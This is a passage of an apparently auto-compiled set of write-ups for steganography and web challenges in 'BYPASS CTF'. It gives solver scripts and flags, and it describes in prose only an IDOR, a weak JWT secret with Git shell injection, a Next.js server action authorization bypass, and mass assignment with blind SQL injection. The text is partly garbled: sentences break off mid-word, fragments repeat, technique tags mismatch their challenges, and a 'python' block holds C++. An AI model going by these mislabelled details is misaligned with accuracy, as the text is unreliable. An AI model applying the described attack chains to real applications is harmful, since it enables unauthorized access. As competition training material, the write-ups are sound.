    ks = hashlib.shake_256(seed).digest(len(ct))
    pt_z = bytes(a ^ b for a, b in zip(ct, ks))
    pt = zlib.decompress(pt_z)
    if pt[:4] == b"NRC4":
        off = 4
        items = []
        while off < len(pt):
            (ln,) = struct.unpack_from("<I", pt, off)
            off += 4
            raw_item = pt[off:off+ln]
            off += ln
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}
```

## Takeaway
1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory.

---

### Nocturne Relay

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resource

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/Nocture Relay/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Nocture%20Relay)
- **Key Artifacts:** `Nocturne_Relay.wav`

## Challenge Overview & Key Insight
An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)

**Recon & Observations:** Analyzed provided Steganography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2.

1. 1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`
2. Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide
3. Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR
4. C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr

## Key Commands / Script
```python
import struct, hashlib, zlib, json, pickle, os

SCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'
INIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'

def load_records():
    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:
        return pickle.load(f)

def decrypt_chunk(seq, prev_str, records=None):
    if records is None:
        records = load_records()
    ct = records[seq - 1]
    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    raw = bytes(a ^ b for a, b in zip(ct, ks))
    if seq == len(records):
        try:
            pt = zlib.decompress(raw)
            return pt.decode('utf-8')
        except Exception:
            return raw.decode('utf-8')
    pt = zlib.decompress(raw)
    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'
    pos = 4
    items = []
    while pos + 4 <= len(pt):
        ln = struct.unpack('<I', pt[pos:pos+4])[0]
        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))
        pos += 4 + ln
    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'
    return items
```

## Verified Flag
```text
BYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}
```

## Takeaway
1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3.

---

### The Brick Tax

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Challenge Description
> Approach-First Steganography & Combinatorial Optimization: D4 Tile Normalization, Hamming(15,11) Edge Jigsaw, Broken-Profile Domino DP & 50-Bit Simulated Annealing

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/the-brick-tax/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-brick-tax)
- **Key Artifacts:** `SOLVED_add.png`, `SOLVED_add_inv.png`, `SOLVED_sub.png`, `SOLVED_sub_inv.png`, `SOLVED_wall.png`

## Challenge Overview & Key Insight
The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1.

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png). 2.

1. Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles.
2. Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.

## Verified Flag
```text
BYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}
```

## Takeaway
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### The Colours We Lost

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** LSB / Stego, Heap / ROP Pwn, Geolocation / OSINT, SAT / Z3 Solver

## Challenge Description
> Approach-First Steganography & OSINT Analysis: Lossless Artifact Triage, RGB Bit-Plane 0 Extraction, what3words Geocoding & Coordinate Rounding

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads.

**Recon & Observations:** Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3.

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

1. Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common
2. Triage & Upload-Reencoding Guardrail: Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND...
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.
4. Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.

## Verified Flag
```text
BYPASS_CTF{18.607,73.875}
```

## Takeaway
Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.

---

### The Drawer Ledger

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Challenge Description
> Palette-Alias Steganography, Permutation Recovery, DRWR SAT Solving & RM(4,10) Reed-Muller Majority-Logic Decoding

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/the-drawer-ledger/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-drawer-ledger)
- **Key Artifacts:** `The_Drawer_Ledger (1).png`

## Challenge Overview & Key Insight
The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times.

**Recon & Observations:** Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:

## Step-by-Step Approach / Exploit / Math
4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout Because each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.

1. Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero...
2. Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero...
3. Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout
4. Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).
5. Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.

## Verified Flag
```text
BYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}
```

## Takeaway
Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.

---

### The Ladder Tax

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn

## Challenge Description
> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final rout

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/Ladder Tax/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Ladder%20Tax)
- **Key Artifacts:** `The_Ladder_Tax.png`

## Challenge Overview & Key Insight
Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. > > Flag format: `BYPASS_CTF{...}` > > fyi, these images are ai generated, we ran out of memes xD Provided Resources: - `The_Ladder_Tax.png` — `9,654,177`-byte APNG (`960×960`, RGB, 8-bit, 129 frames),...

**Recon & Observations:** Analyzed provided Steganography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. Hadamard Exposure Unmixing (Frames 1–8): Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2.

1. 1. The Ladder Tax: Points: 150 Author: `jasuskixd`
2. Challenge Description: > Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a
3. Solution: #### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a sin
4. C. Missing Information: - Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.js

## Key Commands / Script
```python
#include <bits/stdc++.h>
using namespace std;

static const int N = 43;
static const int LR_MAX = 4;
static const int LD_MAX = 6;
static const int T_MAX = 22;
static const int S_MOD = 11;
static const uint64_t INF = ~0ULL;

// Dimensions: [43][43][5][7][23][2][11]
static const size_t S1 = 11;
static const size_t S2 = 2 * S1;
static const size_t S3 = 23 * S2;
static const size_t S4 = 7 * S3;
static const size_t S5 = 5 * S4;
static const size_t S6 = 43 * S5;
static const size_t TOT = 43 * S6;

inline size_t idx(int r, int c, int lr, int ld, int t, int d, int st) {
    return (size_t)r * S6 + (size_t)c * S5 + (size_t)lr * S4 + (size_t)ld * S3 + (size_t)t * S2 + (size_t)d * S1 + (size_t)st;
}

int main() {
    int M[N][N];
    FILE *f = fopen("/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/grid.txt", "r");
    if (!f) { perror("grid.txt"); return 1; }
    for (int r = 0; r < N; r++)
        for (int c = 0; c < N; c++)
            if (fscanf(f, "%d", &M[r][c]) != 1) return 2;
    fclose(f);

    int stamp[N][N], base_p[N][N], base_s[N][N];
    for (int r = 0; r < N; r++) {
        for (int c = 0; c < N; c++) {
            int v = M[r][c];
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}
```

## Takeaway
- Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.json`, `data.npz`, `grid.txt`, `path.json`, `inner.json`, `solve_dp.cpp`, `solve_hnp.py`,...

---

### The Last Exposure

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> AVI Frame Forensics: DVR Recovery Headers, CAP-ID Exposure Grouping, ±4 Intensity Bitmap Extraction & SHA-256 Chain Traversal

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD timestamp/capture ID, an audit trailer and recovery headers embedded in the opening and closing frames reveal a cryptographic archive split across matching exposure pairs.

**Recon & Observations:** Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).

## Step-by-Step Approach / Exploit / Math
4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959) Frames 0–71 contain the DVR recovery specification, and frames 912–959 contain the closing audit trailer. Together they define the exact chain parameters and pairing rule: START TAG: 9f07be62

1. Executive Summary & Threat/Puzzle Model: The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8).
2. Artifact Triage & Container/Filesystem Forensics: Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes).
3. Step-by-Step Technical Walkthrough: 4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959)
4. Visual Evidence & Screenshot Integration: Figure 3.1 — DVR Recovery Header (frame_0.png) specifying START TAG: 9f07be62, ARCHIVE BLOCK COUNT: 05, and SHA-256 TAG formula.
5. Remediation & Defensive Takeaways: Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization...

## Verified Flag
```text
BYPASS_CTF{th3_c4m3r4_n3v3r_bl1nk3d}
```

## Takeaway
Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required.

---

## Web

### Build Games

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, SQLi / Web

## Challenge Description
> 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources:

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Web/Build Games/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/Build%20Games)

## Challenge Overview & Key Insight
🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources: - Challenge URL: `http://20.207.193.56:8081` - Demo account: `priya` / `priya123` - Original challenge screenshot: `image(20261228-212636).webp` - Recovered solving transcript: `Pasted markdown(20261228-212655).md` - Original...

**Recon & Observations:** Analyzed provided Web artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route.

1. Challenge Description: > 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided R
2. Solution: #### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to rec
3. C. Missing Information: - Official platform category label and challenge ordering. - Flag submission acceptance screenshot or scoreboard record, if available. - Original standalone HTML and cook
4. D. Recovery Provenance: The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversa

## Verified Flag
```text
BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}
```

## Takeaway
The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversation transcript and original saved terminal log.

---

### InternalOps

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Web

## Challenge Description
> A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it shoul

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Web/InternalOps/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/InternalOps)
- **Key Artifacts:** `InternalOps PS.webp`

## Challenge Overview & Key Insight
A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.

**Recon & Observations:** A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.

## Step-by-Step Approach / Exploit / Math
The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.

1. Challenge description: A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted tha
2. Approach: The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository sett
3. 1. Authentication weakness: The application reportedly used a predictable fallback JWT signing secret when a deployment-specific secret was not configured. This undermined the authenticity of the to
4. 2. Unsafe repository processing: The repository management feature reportedly incorporated configuration fields into shell-based Git operations without a safe argument boundary.
5. 3. Result: The supplied solution records that command results were visible in the application's repository output and that the challenge flag was recovered. Flag: `BYPASS{315ab86e7c

## Verified Flag
```text
BYPASS{315ab86e7c2e336503739613bb7adda1}
```

## Takeaway
- Require a strong, unique signing secret and reject missing or insecure production configuration. - Validate administrative authorization using server-side identity and permission checks.

---

### Need To Know

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** ELF / Binary RE, SQLi / Web

## Challenge Description
> Next.js Server Action Authorization Bypass: Client-Side Chunk Enumeration & Unprotected rotateMasterKey Invocation

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI. Although the /dashboard page conditionally renders an admin panel based on role === "admin", Next.js bundles the underlying Server Action reference into the public client JavaScript chunk /_next/static/chunks/app/dashboard/page-072a1462d7823250.js.

**Recon & Observations:** Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle:

## Step-by-Step Approach / Exploit / Math
Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated. Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)

1. Executive Summary & Threat/Puzzle Model: Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI.
2. Artifact Triage & Endpoint/Bundle Enumeration: Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM.
3. Step-by-Step Technical Walkthrough: 4.1 Client-Side Role Gating vs. Exposed Server Action ID
4. Reconstructed Exploit Flow & Evidence Note: Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network...
5. Remediation & Defensive Takeaways: Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server...

## Verified Flag
```text
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Takeaway
Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function itself before executing privileged logic.

---

### Paper Trail (Vantage Markets)

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** SQLi / Web

## Challenge Description
> Approach-First Web Exploitation: Mass-Assignment Role Escalation, Time-Based Blind SQLi on /api/activation-probe & Admin Flag Retrieval

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS routes reveals a two-part exploit chain: (1) POST /api/register is vulnerable to mass assignment on the role field, allowing creation of an admin account that remains gated behind account activation (403 'account not active'); and (2) POST...

**Recon & Observations:** Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:

## Step-by-Step Approach / Exploit / Math
Before isolating the working chain, five alternative hypotheses were tested and ruled out:

1. Executive Summary: Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS route
2. Reconnaissance & Endpoint Surface: Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:
3. Failed Hypotheses & Dead-End Ledger: Before isolating the working chain, five alternative hypotheses were tested and ruled out:
4. Step-by-Step Technical Walkthrough: 4.1 Mass-Assignment Privilege Escalation (POST /api/register)
5. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): Mass Assignment, Blind SQLi on /api/activation-probe & Admin Flag Retrieval.

## Verified Flag
```text
bypass{f5b39799929fb13f268d5c13}
```

## Takeaway
Strict Registration Allowlisting: Explicitly allowlist user-supplied fields on POST /api/register (username, email, password) and hardcode role='user' server-side so callers can never inject privileged roles.

---
